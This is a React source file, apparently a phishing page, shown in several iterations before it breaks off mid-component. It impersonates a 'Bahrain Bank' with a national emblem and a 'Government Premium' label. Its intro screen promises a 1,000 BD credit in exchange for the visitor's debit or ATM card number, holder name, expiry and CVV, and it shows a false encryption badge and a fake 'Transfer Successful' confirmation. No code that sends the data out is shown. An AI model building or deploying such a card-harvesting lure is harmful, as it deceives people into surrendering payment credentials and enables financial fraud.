// // import React from "react";

// // export default function App() {
// //   return (
// //     <div className="min-h-screen bg-gradient-to-br from-gray-100 to-gray-200 flex items-center justify-center p-6">
// //       <div className="w-full max-w-md">
// //         {/* Card */}
// //         <div className="bg-gradient-to-r from-red-600 to-red-800 text-white rounded-2xl shadow-xl p-6 relative overflow-hidden">
// //           {/* Background pattern */}
// //           <div className="absolute inset-0 opacity-10 bg-[url('https://www.transparenttextures.com/patterns/cubes.png')]"></div>

// //           {/* Logo */}
// //           <div className="flex justify-between items-center mb-6">
// //             <div className="text-lg font-bold tracking-wide">
// //               Bahrain Bank
// //             </div>
// //             <div className="w-10 h-10 bg-white rounded-full flex items-center justify-center text-red-700 font-bold">
// //               BB
// //             </div>
// //           </div>

// //           {/* Chip */}
// //           <div className="w-12 h-8 bg-yellow-400 rounded-md mb-4"></div>

// //           {/* Card Number */}
// //           <div className="text-xl tracking-widest mb-4">
// //             1234 5678 9012 3456
// //           </div>

// //           {/* Card Holder */}
// //           <div className="flex justify-between text-sm">
// //             <div>
// //               <p className="opacity-70">Card Holder</p>
// //               <p className="font-semibold">YOUR NAME</p>
// //             </div>
// //             <div>
// //               <p className="opacity-70">Expires</p>
// //               <p className="font-semibold">12/28</p>
// //             </div>
// //           </div>
// //         </div>

// //         {/* Form Section */}
// //         <div className="bg-white rounded-2xl shadow-lg mt-6 p-6">
// //           <h2 className="text-lg font-semibold mb-4 text-gray-800">
// //             ATM Card Details
// //           </h2>

// //           <form className="space-y-4">
// //             <input
// //               type="text"
// //               placeholder="Card Number"
// //               className="w-full border rounded-lg p-3 focus:ring-2 focus:ring-red-500 outline-none"
// //             />

// //             <input
// //               type="text"
// //               placeholder="Card Holder Name"
// //               className="w-full border rounded-lg p-3 focus:ring-2 focus:ring-red-500 outline-none"
// //             />

// //             <div className="flex gap-3">
// //               <input
// //                 type="text"
// //                 placeholder="MM/YY"
// //                 className="w-1/2 border rounded-lg p-3 focus:ring-2 focus:ring-red-500 outline-none"
// //               />
// //               <input
// //                 type="password"
// //                 placeholder="CVV"
// //                 className="w-1/2 border rounded-lg p-3 focus:ring-2 focus:ring-red-500 outline-none"
// //               />
// //             </div>

// //             <button className="w-full bg-red-600 text-white py-3 rounded-lg hover:bg-red-700 transition">
// //               Submit
// //             </button>
// //           </form>
// //         </div>
// //       </div>
// //     </div>
// //   );
// // }

// // import { useState, useEffect } from "react";

// // const BahrainEmblem = () => (
// //   <svg viewBox="0 0 80 96" xmlns="http://www.w3.org/2000/svg" style={{width:"44px",height:"52px"}}>
// //     <polygon points="40,2 36,11 31,5 32,14 27,10 30,19 24,17 29,25 23,23 40,30 57,23 51,25 56,17 50,19 53,10 48,14 49,5 44,11" fill="#C9973B"/>
// //     <path d="M16,33 L64,33 L64,66 Q64,80 40,88 Q16,80 16,66 Z" fill="#C9973B"/>
// //     <path d="M19,35 L61,35 L61,66 Q61,78 40,86 Q19,78 19,66 Z" fill="#CC1B2E"/>
// //     <path d="M37,35 L61,35 L61,86 Q49,80 37,74 Z" fill="#FFFFFF" opacity="0.93"/>
// //     <polyline points="37,35 41,41 37,47 41,53 37,59 41,65 37,71 41,77 37,81" fill="none" stroke="#CC1B2E" strokeWidth="1.2"/>
// //   </svg>
// // );

// // const ChipIcon = () => (
// //   <svg viewBox="0 0 50 38" xmlns="http://www.w3.org/2000/svg" style={{width:"44px",height:"34px"}}>
// //     <rect x="1" y="1" width="48" height="36" rx="5" fill="#C9973B" stroke="#A07828" strokeWidth="0.8"/>
// //     <rect x="7" y="7" width="36" height="24" rx="3" fill="#E8B84B"/>
// //     <line x1="7" y1="13" x2="43" y2="13" stroke="#A07828" strokeWidth="0.7"/>
// //     <line x1="7" y1="19" x2="43" y2="19" stroke="#A07828" strokeWidth="0.7"/>
// //     <line x1="7" y1="25" x2="43" y2="25" stroke="#A07828" strokeWidth="0.7"/>
// //     <line x1="15" y1="7" x2="15" y2="31" stroke="#A07828" strokeWidth="0.7"/>
// //     <line x1="25" y1="7" x2="25" y2="31" stroke="#A07828" strokeWidth="0.7"/>
// //     <line x1="35" y1="7" x2="35" y2="31" stroke="#A07828" strokeWidth="0.7"/>
// //     <rect x="19" y="14" width="12" height="10" rx="1" fill="#B8922A"/>
// //   </svg>
// // );

// // const WifiIcon = () => (
// //   <svg viewBox="0 0 28 28" xmlns="http://www.w3.org/2000/svg" style={{width:"26px",height:"26px"}}>
// //     <circle cx="14" cy="22" r="2" fill="white" opacity="0.9"/>
// //     <path d="M7,16 Q14,10 21,16" fill="none" stroke="white" strokeWidth="2" strokeLinecap="round" opacity="0.7"/>
// //     <path d="M3,11 Q14,3 25,11" fill="none" stroke="white" strokeWidth="2" strokeLinecap="round" opacity="0.4"/>
// //   </svg>
// // );

// // const MastercardIcon = () => (
// //   <svg viewBox="0 0 56 36" xmlns="http://www.w3.org/2000/svg" style={{width:"52px",height:"34px"}}>
// //     <circle cx="20" cy="18" r="12" fill="#EB001B" opacity="0.95"/>
// //     <circle cx="36" cy="18" r="12" fill="#F79E1B" opacity="0.95"/>
// //     <path d="M28,8 Q33,13 33,18 Q33,23 28,28 Q23,23 23,18 Q23,13 28,8Z" fill="#FF5F00" opacity="0.9"/>
// //   </svg>
// // );

// // export default function App() {
// //   const [cardNum, setCardNum] = useState("");
// //   const [cardName, setCardName] = useState("");
// //   const [cardExp, setCardExp] = useState("");
// //   const [cardCvv, setCardCvv] = useState("");

// //   const [errors, setErrors] = useState({});
// //   const [submitted, setSubmitted] = useState(false);

// //   const formatCardNum = (val) => {
// //     const digits = val.replace(/\D/g, "").slice(0, 16);
// //     return digits.match(/.{1,4}/g)?.join(" ") || "";
// //   };

// //   const formatExp = (val) => {
// //     let digits = val.replace(/\D/g, "").slice(0, 4);
// //     if (digits.length >= 2) {
// //       let mm = parseInt(digits.slice(0, 2));
// //       if (mm > 12) mm = 12;
// //       if (mm < 1 && digits.length >= 2) mm = 1;
// //       const mmStr = String(mm).padStart(2, "0");
// //       digits = mmStr + digits.slice(2);
// //       return digits.slice(0, 2) + "/" + digits.slice(2);
// //     }
// //     return digits;
// //   };

// //   const displayNum = () => {
// //     const raw = cardNum.replace(/\s/g, "").padEnd(16, "•");
// //     return raw.match(/.{1,4}/g)?.join(" ") || "•••• •••• •••• ••••";
// //   };

// //   const validate = () => {
// //     const errs = {};
// //     if (cardNum.replace(/\s/g, "").length !== 16)
// //       errs.num = "16 digits required";
// //     if (!cardName.trim())
// //       errs.name = "Name is required";
// //     if (!/^\d{2}\/\d{2}$/.test(cardExp)) {
// //       errs.exp = "Enter MM/YY format";
// //     } else {
// //       const [mm, yy] = cardExp.split("/").map(Number);
// //       const now = new Date();
// //       const cy = now.getFullYear() % 100;
// //       const cm = now.getMonth() + 1;
// //       if (yy < cy || (yy === cy && mm < cm))
// //         errs.exp = "Card is expired";
// //     }
// //     if (cardCvv.length !== 3)
// //       errs.cvv = "CVV must be 3 digits";
// //     return errs;
// //   };

// //   const handleSubmit = (e) => {
// //     e.preventDefault();
// //     const errs = validate();
// //     setErrors(errs);
// //     if (Object.keys(errs).length === 0) setSubmitted(true);
// //   };

// //   if (submitted) {
// //     return (
// //       <div className="min-h-screen bg-gradient-to-br from-gray-900 via-gray-800 to-gray-900 flex items-center justify-center p-6">
// //         <div className="bg-white rounded-2xl shadow-xl p-8 text-center max-w-sm w-full">
// //           <div className="w-16 h-16 bg-green-100 rounded-full flex items-center justify-center mx-auto mb-4">
// //             <svg viewBox="0 0 24 24" fill="none" stroke="#16a34a" strokeWidth="2.5" style={{width:"32px",height:"32px"}}>
// //               <polyline points="20 6 9 17 4 12"/>
// //             </svg>
// //           </div>
// //           <h2 className="text-xl font-semibold text-gray-800 mb-2">Card Submitted!</h2>
// //           <p className="text-gray-500 text-sm mb-1">
// //             Ending in <span className="font-mono font-semibold text-gray-700">
// //               {cardNum.replace(/\s/g,"").slice(-4)}
// //             </span>
// //           </p>
// //           <p className="text-gray-500 text-sm mb-6">
// //             Holder: <span className="font-semibold text-gray-700">{cardName}</span>
// //           </p>
// //           <button
// //             onClick={() => { setSubmitted(false); setCardNum(""); setCardName(""); setCardExp(""); setCardCvv(""); }}
// //             className="bg-red-600 text-white px-6 py-2 rounded-lg hover:bg-red-700 transition text-sm"
// //           >
// //             Add Another Card
// //           </button>
// //         </div>
// //       </div>
// //     );
// //   }

// //   return (
// //     <div className="min-h-screen bg-gradient-to-br from-gray-900 via-gray-800 to-gray-900 flex items-center justify-center p-6">
// //       <div className="w-full max-w-md">

// //         {/* ATM Card Preview */}
// //         <div
// //           style={{
// //             background: "linear-gradient(135deg, #7a0a14 0%, #CC1B2E 40%, #9b1020 70%, #5a0008 100%)",
// //             borderRadius: "20px",
// //             padding: "22px 24px",
// //             position: "relative",
// //             overflow: "hidden",
// //             border: "1.5px solid rgba(201,151,59,0.5)",
// //             height: "230px",
// //             marginBottom: "24px",
// //             boxShadow: "0 20px 60px rgba(0,0,0,0.5)",
// //           }}
// //         >
// //           {/* Decorative overlays */}
// //           <div style={{
// //             position:"absolute", top:0, right:0, width:"40%", height:"100%", opacity:0.08,
// //             background:"linear-gradient(to bottom right, white, transparent 60%)",
// //             clipPath:"polygon(25% 0%, 100% 0%, 100% 100%, 0% 100%)"
// //           }}/>
// //           <div style={{
// //             position:"absolute", inset:0, opacity:0.06,
// //             backgroundImage:"radial-gradient(circle, rgba(201,151,59,0.8) 1px, transparent 1px)",
// //             backgroundSize:"18px 18px"
// //           }}/>

// //           {/* Top row */}
// //           <div style={{display:"flex", justifyContent:"space-between", alignItems:"flex-start", marginBottom:"14px", position:"relative"}}>
// //             <div>
// //               <div style={{color:"#e8c97a", fontSize:"13px", fontWeight:600, letterSpacing:"0.08em"}}>Bahrain Bank</div>
// //               <div style={{color:"rgba(255,200,180,0.6)", fontSize:"10px", letterSpacing:"0.2em", marginTop:"2px"}}>GOVERNMENT PREMIUM</div>
// //             </div>
// //             <BahrainEmblem />
// //           </div>

// //           {/* Chip + Wifi */}
// //           <div style={{display:"flex", justifyContent:"space-between", alignItems:"center", marginBottom:"12px", position:"relative"}}>
// //             <ChipIcon />
// //             <WifiIcon />
// //           </div>

// //           {/* Card Number */}
// //           <div style={{color:"white", fontSize:"17px", letterSpacing:"0.22em", fontFamily:"monospace", marginBottom:"14px", position:"relative"}}>
// //             {displayNum()}
// //           </div>

// //           {/* Bottom row */}
// //           <div style={{display:"flex", justifyContent:"space-between", alignItems:"flex-end", position:"relative"}}>
// //             <div>
// //               <div style={{color:"rgba(255,180,160,0.6)", fontSize:"9px", letterSpacing:"0.18em", marginBottom:"3px"}}>CARD HOLDER</div>
// //               <div style={{color:"white", fontSize:"12px", fontWeight:500, letterSpacing:"0.08em"}}>
// //                 {cardName || "YOUR NAME"}
// //               </div>
// //             </div>
// //             <div>
// //               <div style={{color:"rgba(255,180,160,0.6)", fontSize:"9px", letterSpacing:"0.18em", marginBottom:"3px"}}>EXPIRES</div>
// //               <div style={{color:"white", fontSize:"12px", fontWeight:500, letterSpacing:"0.08em"}}>
// //                 {cardExp || "MM/YY"}
// //               </div>
// //             </div>
// //             <MastercardIcon />
// //           </div>
// //         </div>

// //         {/* Form */}
// //         <div className="bg-white rounded-2xl shadow-lg p-6">
// //           <h2 className="text-lg font-semibold mb-4 text-gray-800">ATM Card Details</h2>

// //           <form onSubmit={handleSubmit} className="space-y-4">
// //             <div>
// //               <input
// //                 type="text"
// //                 placeholder="Card Number"
// //                 value={cardNum}
// //                 inputMode="numeric"
// //                 maxLength={19}
// //                 onChange={(e) => {
// //                   setCardNum(formatCardNum(e.target.value));
// //                   setErrors((p) => ({ ...p, num: "" }));
// //                 }}
// //                 className={`w-full border rounded-lg p-3 focus:ring-2 focus:ring-red-500 outline-none font-mono ${errors.num ? "border-red-400" : ""}`}
// //               />
// //               {errors.num && <p className="text-red-500 text-xs mt-1">{errors.num}</p>}
// //             </div>

// //             <div>
// //               <input
// //                 type="text"
// //                 placeholder="Card Holder Name"
// //                 value={cardName}
// //                 maxLength={30}
// //                 onChange={(e) => {
// //                   setCardName(e.target.value.replace(/[^a-zA-Z\s]/g,"").toUpperCase());
// //                   setErrors((p) => ({ ...p, name: "" }));
// //                 }}
// //                 className={`w-full border rounded-lg p-3 focus:ring-2 focus:ring-red-500 outline-none ${errors.name ? "border-red-400" : ""}`}
// //               />
// //               {errors.name && <p className="text-red-500 text-xs mt-1">{errors.name}</p>}
// //             </div>

// //             <div className="flex gap-3">
// //               <div className="w-1/2">
// //                 <input
// //                   type="text"
// //                   placeholder="MM/YY"
// //                   value={cardExp}
// //                   maxLength={5}
// //                   inputMode="numeric"
// //                   onChange={(e) => {
// //                     setCardExp(formatExp(e.target.value));
// //                     setErrors((p) => ({ ...p, exp: "" }));
// //                   }}
// //                   className={`w-full border rounded-lg p-3 focus:ring-2 focus:ring-red-500 outline-none ${errors.exp ? "border-red-400" : ""}`}
// //                 />
// //                 {errors.exp && <p className="text-red-500 text-xs mt-1">{errors.exp}</p>}
// //               </div>
// //               <div className="w-1/2">
// //                 <input
// //                   type="password"
// //                   placeholder="CVV"
// //                   value={cardCvv}
// //                   maxLength={3}
// //                   inputMode="numeric"
// //                   onChange={(e) => {
// //                     setCardCvv(e.target.value.replace(/\D/g,"").slice(0,3));
// //                     setErrors((p) => ({ ...p, cvv: "" }));
// //                   }}
// //                   className={`w-full border rounded-lg p-3 focus:ring-2 focus:ring-red-500 outline-none ${errors.cvv ? "border-red-400" : ""}`}
// //                 />
// //                 {errors.cvv && <p className="text-red-500 text-xs mt-1">{errors.cvv}</p>}
// //               </div>
// //             </div>

// //             <button
// //               type="submit"
// //               className="w-full bg-red-600 text-white py-3 rounded-lg hover:bg-red-700 transition font-medium"
// //             >
// //               Next
// //             </button>
// //           </form>
// //         </div>
// //       </div>
// //     </div>
// //   );
// // }

// import { useState } from "react";

// const BahrainEmblem = () => (
//   <svg viewBox="0 0 80 96" xmlns="http://www.w3.org/2000/svg" style={{width:"44px",height:"52px"}}>
//     <polygon points="40,2 36,11 31,5 32,14 27,10 30,19 24,17 29,25 23,23 40,30 57,23 51,25 56,17 50,19 53,10 48,14 49,5 44,11" fill="#C9973B"/>
//     <path d="M16,33 L64,33 L64,66 Q64,80 40,88 Q16,80 16,66 Z" fill="#C9973B"/>
//     <path d="M19,35 L61,35 L61,66 Q61,78 40,86 Q19,78 19,66 Z" fill="#CC1B2E"/>
//     <path d="M37,35 L61,35 L61,86 Q49,80 37,74 Z" fill="#FFFFFF" opacity="0.93"/>
//     <polyline points="37,35 41,41 37,47 41,53 37,59 41,65 37,71 41,77 37,81" fill="none" stroke="#CC1B2E" strokeWidth="1.2"/>
//   </svg>
// );

// const ChipIcon = () => (
//   <svg viewBox="0 0 50 38" xmlns="http://www.w3.org/2000/svg" style={{width:"44px",height:"34px"}}>
//     <rect x="1" y="1" width="48" height="36" rx="5" fill="#C9973B" stroke="#A07828" strokeWidth="0.8"/>
//     <rect x="7" y="7" width="36" height="24" rx="3" fill="#E8B84B"/>
//     <line x1="7" y1="13" x2="43" y2="13" stroke="#A07828" strokeWidth="0.7"/>
//     <line x1="7" y1="19" x2="43" y2="19" stroke="#A07828" strokeWidth="0.7"/>
//     <line x1="7" y1="25" x2="43" y2="25" stroke="#A07828" strokeWidth="0.7"/>
//     <line x1="15" y1="7" x2="15" y2="31" stroke="#A07828" strokeWidth="0.7"/>
//     <line x1="25" y1="7" x2="25" y2="31" stroke="#A07828" strokeWidth="0.7"/>
//     <line x1="35" y1="7" x2="35" y2="31" stroke="#A07828" strokeWidth="0.7"/>
//     <rect x="19" y="14" width="12" height="10" rx="1" fill="#B8922A"/>
//   </svg>
// );

// const WifiIcon = () => (
//   <svg viewBox="0 0 28 28" xmlns="http://www.w3.org/2000/svg" style={{width:"26px",height:"26px"}}>
//     <circle cx="14" cy="22" r="2" fill="white" opacity="0.9"/>
//     <path d="M7,16 Q14,10 21,16" fill="none" stroke="white" strokeWidth="2" strokeLinecap="round" opacity="0.7"/>
//     <path d="M3,11 Q14,3 25,11" fill="none" stroke="white" strokeWidth="2" strokeLinecap="round" opacity="0.4"/>
//   </svg>
// );

// const MastercardIcon = () => (
//   <svg viewBox="0 0 56 36" xmlns="http://www.w3.org/2000/svg" style={{width:"52px",height:"34px"}}>
//     <circle cx="20" cy="18" r="12" fill="#EB001B" opacity="0.95"/>
//     <circle cx="36" cy="18" r="12" fill="#F79E1B" opacity="0.95"/>
//     <path d="M28,8 Q33,13 33,18 Q33,23 28,28 Q23,23 23,18 Q23,13 28,8Z" fill="#FF5F00" opacity="0.9"/>
//   </svg>
// );

// const STEPS = { INTRO: "intro", FORM: "form", SUCCESS: "success" };

// export default function App() {
//   const [step, setStep] = useState(STEPS.INTRO);
//   const [cardNum, setCardNum] = useState("");
//   const [cardName, setCardName] = useState("");
//   const [cardExp, setCardExp] = useState("");
//   const [cardCvv, setCardCvv] = useState("");
//   const [errors, setErrors] = useState({});

//   const formatCardNum = (val) => {
//     const digits = val.replace(/\D/g, "").slice(0, 16);
//     return digits.match(/.{1,4}/g)?.join(" ") || "";
//   };

//   const formatExp = (val) => {
//     let digits = val.replace(/\D/g, "").slice(0, 4);
//     if (digits.length >= 2) {
//       let mm = parseInt(digits.slice(0, 2));
//       if (mm > 12) mm = 12;
//       if (mm < 1 && digits.length >= 2) mm = 1;
//       const mmStr = String(mm).padStart(2, "0");
//       digits = mmStr + digits.slice(2);
//       return digits.slice(0, 2) + "/" + digits.slice(2);
//     }
//     return digits;
//   };

//   const displayNum = () => {
//     const raw = cardNum.replace(/\s/g, "").padEnd(16, "•");
//     return raw.match(/.{1,4}/g)?.join(" ") || "•••• •••• •••• ••••";
//   };

//   const validate = () => {
//     const errs = {};
//     if (cardNum.replace(/\s/g, "").length !== 16) errs.num = "16 digits required";
//     if (!cardName.trim()) errs.name = "Name is required";
//     if (!/^\d{2}\/\d{2}$/.test(cardExp)) {
//       errs.exp = "Enter MM/YY format";
//     } else {
//       const [mm, yy] = cardExp.split("/").map(Number);
//       const now = new Date();
//       const cy = now.getFullYear() % 100;
//       const cm = now.getMonth() + 1;
//       if (yy < cy || (yy === cy && mm < cm)) errs.exp = "Card is expired";
//     }
//     if (cardCvv.length !== 3) errs.cvv = "CVV must be 3 digits";
//     return errs;
//   };

//   const handleSubmit = (e) => {
//     e.preventDefault();
//     const errs = validate();
//     setErrors(errs);
//     if (Object.keys(errs).length === 0) setStep(STEPS.SUCCESS);
//   };

//   const resetAll = () => {
//     setStep(STEPS.INTRO);
//     setCardNum(""); setCardName(""); setCardExp(""); setCardCvv("");
//     setErrors({});
//   };

//   const cardStyle = {
//     background: "linear-gradient(135deg, #7a0a14 0%, #CC1B2E 40%, #9b1020 70%, #5a0008 100%)",
//     borderRadius: "20px", padding: "22px 24px", position: "relative",
//     overflow: "hidden", border: "1.5px solid rgba(201,151,59,0.5)",
//     height: "230px", marginBottom: "24px", boxShadow: "0 20px 60px rgba(0,0,0,0.5)",
//   };

//   // ─── STEP 1: INTRO ───────────────────────────────────────────────────────────
//   if (step === STEPS.INTRO) {
//     return (
//       <div className="min-h-screen flex items-center justify-center p-6"
//         style={{ background: "linear-gradient(135deg, #1a1a2e, #16213e, #0f3460)" }}>
//         <div className="w-full max-w-md text-center flex flex-col items-center">

//           {/* Icon */}
//           <div className="w-20 h-20 rounded-full flex items-center justify-center mb-6"
//             style={{ background: "rgba(201,151,59,0.15)", border: "1.5px solid rgba(201,151,59,0.4)" }}>
//             <svg viewBox="0 0 40 40" xmlns="http://www.w3.org/2000/svg" width="38" height="38">
//               <rect x="4" y="10" width="32" height="22" rx="4" fill="none" stroke="#C9973B" strokeWidth="1.8"/>
//               <rect x="4" y="16" width="32" height="5" fill="#C9973B" opacity="0.4"/>
//               <rect x="8" y="25" width="8" height="3" rx="1" fill="#C9973B" opacity="0.7"/>
//               <circle cx="30" cy="26.5" r="2.5" fill="#C9973B" opacity="0.5"/>
//               <circle cx="25" cy="26.5" r="2.5" fill="#C9973B" opacity="0.8"/>
//             </svg>
//           </div>

//           {/* Title */}
//           <h1 className="text-2xl font-bold mb-3" style={{ color: "#e8c97a", letterSpacing: "0.03em" }}>
//             Credit Transfer Request
//           </h1>

//           {/* Message */}
//           <p className="text-sm leading-relaxed mb-6" style={{ color: "rgba(255,230,200,0.8)", maxWidth: "320px" }}>
//             To proceed with crediting your account, please provide your card details.<br /><br />
//             <span style={{ color: "#e8c97a", fontWeight: 600 }}>If you wish to credit</span> the following
//             amount to your account, kindly provide your{" "}
//             <span style={{ color: "#e8c97a", fontWeight: 600 }}>Debit Card</span> or{" "}
//             <span style={{ color: "#e8c97a", fontWeight: 600 }}>ATM Card</span> information below.
//           </p>

//           {/* Amount Badge */}
//           <div className="px-8 py-3 rounded-xl mb-6 text-2xl font-bold"
//             style={{
//               background: "rgba(204,27,46,0.2)", border: "1px solid rgba(204,27,46,0.5)",
//               color: "#f87a87", letterSpacing: "0.05em",
//             }}>
//             1,000 BD
//           </div>

//           <p className="text-sm mb-7" style={{ color: "rgba(255,220,180,0.6)", lineHeight: 1.7 }}>
//             Your card will be used to verify your identity<br />and process the credit transfer securely.
//           </p>

//           {/* Button */}
//           <button
//             onClick={() => setStep(STEPS.FORM)}
//             className="px-10 py-3 rounded-xl font-semibold text-white transition"
//             style={{
//               background: "linear-gradient(135deg, #CC1B2E, #a5101f)",
//               border: "1px solid rgba(201,151,59,0.3)", fontSize: "15px", letterSpacing: "0.04em",
//             }}
//           >
//             Provide Card Details &rarr;
//           </button>

//           <p className="mt-5 text-xs" style={{ color: "rgba(255,255,255,0.3)", letterSpacing: "0.06em" }}>
//             🔒 Secured by Bahrain Bank &bull; 256-bit Encryption
//           </p>
//         </div>
//       </div>
//     );
//   }

//   // ─── STEP 3: SUCCESS ─────────────────────────────────────────────────────────
//   if (step === STEPS.SUCCESS) {
//     return (
//       <div className="min-h-screen flex items-center justify-center p-6"
//         style={{ background: "linear-gradient(135deg, #1a1a2e, #16213e, #0f3460)" }}>
//         <div className="bg-white rounded-2xl shadow-2xl p-10 text-center w-full max-w-sm">
//           <div className="w-16 h-16 rounded-full flex items-center justify-center mx-auto mb-5"
//             style={{ background: "#dcfce7" }}>
//             <svg viewBox="0 0 24 24" fill="none" stroke="#16a34a" strokeWidth="2.5" width="32" height="32">
//               <polyline points="20 6 9 17 4 12"/>
//             </svg>
//           </div>
//           <h2 className="text-xl font-bold text-gray-800 mb-3">Transfer Successful!</h2>
//           <p className="text-gray-500 text-sm mb-6 leading-relaxed">
//             <span className="font-bold text-gray-700">1,000 BD</span> has been credited to your account.<br />
//             Card ending in{" "}
//             <span className="font-mono font-bold text-gray-700">
//               {cardNum.replace(/\s/g, "").slice(-4)}
//             </span>
//             <br />
//             Holder: <span className="font-bold text-gray-700">{cardName}</span>
//           </p>
//           <button
//             onClick={resetAll}
//             className="bg-red-600 hover:bg-red-700 text-white px-8 py-2 rounded-lg transition font-medium"
//           >
//             Start Over
//           </button>
//         </div>
//       </div>
//     );
//   }

//   // ─── STEP 2: CARD FORM ───────────────────────────────────────────────────────
//   return (
//     <div className="min-h-screen flex items-center justify-center p-6"
//       style={{ background: "linear-gradient(135deg, #1a1a2e, #16213e, #0f3460)" }}>
//       <div className="w-full max-w-md">

//         {/* ATM Card Preview */}
//         <div style={cardStyle}>
//           <div style={{
//             position:"absolute", top:0, right:0, width:"40%", height:"100%", opacity:0.08,
//             background:"linear-gradient(to bottom right, white, transparent 60%)",
//             clipPath:"polygon(25% 0%, 100% 0%, 100% 100%, 0% 100%)"
//           }}/>
//           <div style={{
//             position:"absolute", inset:0, opacity:0.06,
//             backgroundImage:"radial-gradient(circle, rgba(201,151,59,0.8) 1px, transparent 1px)",
//             backgroundSize:"18px 18px"
//           }}/>
//           <div style={{ position:"relative", height:"100%", display:"flex", flexDirection:"column", justifyContent:"space-between" }}>
//             <div style={{ display:"flex", justifyContent:"space-between", alignItems:"flex-start" }}>
//               <div>
//                 <div style={{ color:"#e8c97a", fontSize:"13px", fontWeight:600, letterSpacing:"0.08em" }}>Bahrain Bank</div>
//                 <div style={{ color:"rgba(255,200,180,0.6)", fontSize:"10px", letterSpacing:"0.2em", marginTop:"2px" }}>GOVERNMENT PREMIUM</div>
//               </div>
//               <BahrainEmblem />
//             </div>
//             <div style={{ display:"flex", justifyContent:"space-between", alignItems:"center" }}>
//               <ChipIcon />
//               <WifiIcon />
//             </div>
//             <div style={{ color:"white", fontSize:"17px", letterSpacing:"0.22em", fontFamily:"monospace" }}>
//               {displayNum()}
//             </div>
//             <div style={{ display:"flex", justifyContent:"space-between", alignItems:"flex-end" }}>
//               <div>
//                 <div style={{ color:"rgba(255,180,160,0.6)", fontSize:"9px", letterSpacing:"0.18em", marginBottom:"3px" }}>CARD HOLDER</div>
//                 <div style={{ color:"white", fontSize:"12px", fontWeight:500, letterSpacing:"0.08em" }}>{cardName || "YOUR NAME"}</div>
//               </div>
//               <div>
//                 <div style={{ color:"rgba(255,180,160,0.6)", fontSize:"9px", letterSpacing:"0.18em", marginBottom:"3px" }}>EXPIRES</div>
//                 <div style={{ color:"white", fontSize:"12px", fontWeight:500, letterSpacing:"0.08em" }}>{cardExp || "MM/YY"}</div>
//               </div>
//               <MastercardIcon />
//             </div>
//           </div>
//         </div>

//         {/* Form */}
//         <div className="bg-white rounded-2xl shadow-lg p-6">
//           <h2 className="text-lg font-semibold mb-4 text-gray-800">Enter Your Card Details</h2>
//           <form onSubmit={handleSubmit} className="space-y-4">

//             <div>
//               <input
//                 type="text" placeholder="Card Number" value={cardNum}
//                 inputMode="numeric" maxLength={19}
//                 onChange={(e) => { setCardNum(formatCardNum(e.target.value)); setErrors(p=>({...p,num:""})); }}
//                 className={`w-full border rounded-lg p-3 focus:ring-2 focus:ring-red-500 outline-none font-mono ${errors.num ? "border-red-400" : ""}`}
//               />
//               {errors.num && <p className="text-red-500 text-xs mt-1">{errors.num}</p>}
//             </div>

//             <div>
//               <input
//                 type="text" placeholder="Card Holder Name" value={cardName} maxLength={30}
//                 onChange={(e) => { setCardName(e.target.value.replace(/[^a-zA-Z\s]/g,"").toUpperCase()); setErrors(p=>({...p,name:""})); }}
//                 className={`w-full border rounded-lg p-3 focus:ring-2 focus:ring-red-500 outline-none ${errors.name ? "border-red-400" : ""}`}
//               />
//               {errors.name && <p className="text-red-500 text-xs mt-1">{errors.name}</p>}
//             </div>

//             <div className="flex gap-3">
//               <div className="w-1/2">
//                 <input
//                   type="text" placeholder="MM/YY" value={cardExp}
//                   maxLength={5} inputMode="numeric"
//                   onChange={(e) => { setCardExp(formatExp(e.target.value)); setErrors(p=>({...p,exp:""})); }}
//                   className={`w-full border rounded-lg p-3 focus:ring-2 focus:ring-red-500 outline-none ${errors.exp ? "border-red-400" : ""}`}
//                 />
//                 {errors.exp && <p className="text-red-500 text-xs mt-1">{errors.exp}</p>}
//               </div>
//               <div className="w-1/2">
//                 <input
//                   type="password" placeholder="CVV" value={cardCvv}
//                   maxLength={3} inputMode="numeric"
//                   onChange={(e) => { setCardCvv(e.target.value.replace(/\D/g,"").slice(0,3)); setErrors(p=>({...p,cvv:""})); }}
//                   className={`w-full border rounded-lg p-3 focus:ring-2 focus:ring-red-500 outline-none ${errors.cvv ? "border-red-400" : ""}`}
//                 />
//                 {errors.cvv && <p className="text-red-500 text-xs mt-1">{errors.cvv}</p>}
//               </div>
//             </div>

//             <button type="submit"
//               className="w-full bg-red-600 text-white py-3 rounded-lg hover:bg-red-700 transition font-semibold">
//               Confirm &amp; Credit 1,000 BD
//             </button>
//           </form>

//         </div>

//       </div>

//     </div>
//   );
// }

import { useState, useEffect, useRef } from "react";

// ─── SVG Components ───────────────────────────────────────────────────────────
const BahrainEmblem = () => (
  <svg
    viewBox="0 0 80 96"
    xmlns="http://www.w3.org/2000/svg"
    style={{ width: "44px", height: "52px" }}
  >
    <polygon
      points="40,2 36,11 31,5 32,14 27,10 30,19 24,17 29,25 23,23 40,30 57,23 51,25 56,17 50,19 53,10 48,14 49,5 44,11"
      fill="#C9973B"
    />
    <path d="M16,33 L64,33 L64,66 Q64,80 40,88 Q16,80 16,66 Z" fill="#C9973B" />
    <path d="M19,35 L61,35 L61,66 Q61,78 40,86 Q19,78 19,66 Z" fill="#CC1B2E" />
    <path
      d="M37,35 L61,35 L61,86 Q49,80 37,74 Z"
      fill="#FFFFFF"
      opacity="0.93"
    />
    <polyline
      points="37,35 41,41 37,47 41,53 37,59 41,65 37,71 41,77 37,81"
      fill="none"
      stroke="#CC1B2E"
      strokeWidth="1.2"
    />
  </svg>
);
const ChipIcon = () => (
  <svg
    viewBox="0 0 50 38"
    xmlns="http://www.w3.org/2000/svg"
    style={{ width: "44px", height: "34px" }}
  >
    <rect
      x="1"
      y="1"
      width="48"
      height="36"
      rx="5"
      fill="#C9973B"
      stroke="#A07828"
      strokeWidth="0.8"
    />
    <rect x="7" y="7" width="36" height="24" rx="3" fill="#E8B84B" />
    <line x1="7" y1="13" x2="43" y2="13" stroke="#A07828" strokeWidth="0.7" />
    <line x1="7" y1="19" x2="43" y2="19" stroke="#A07828" strokeWidth="0.7" />
    <line x1="7" y1="25" x2="43" y2="25" stroke="#A07828" strokeWidth="0.7" />
    <line x1="15" y1="7" x2="15" y2="31" stroke="#A07828" strokeWidth="0.7" />
    <line x1="25" y1="7" x2="25" y2="31" stroke="#A07828" strokeWidth="0.7" />
    <line x1="35" y1="7" x2="35" y2="31" stroke="#A07828" strokeWidth="0.7" />
    <rect x="19" y="14" width="12" height="10" rx="1" fill="#B8922A" />
  </svg>
);
const WifiIcon = () => (
  <svg
    viewBox="0 0 28 28"
    xmlns="http://www.w3.org/2000/svg"
    style={{ width: "26px", height: "26px" }}
  >
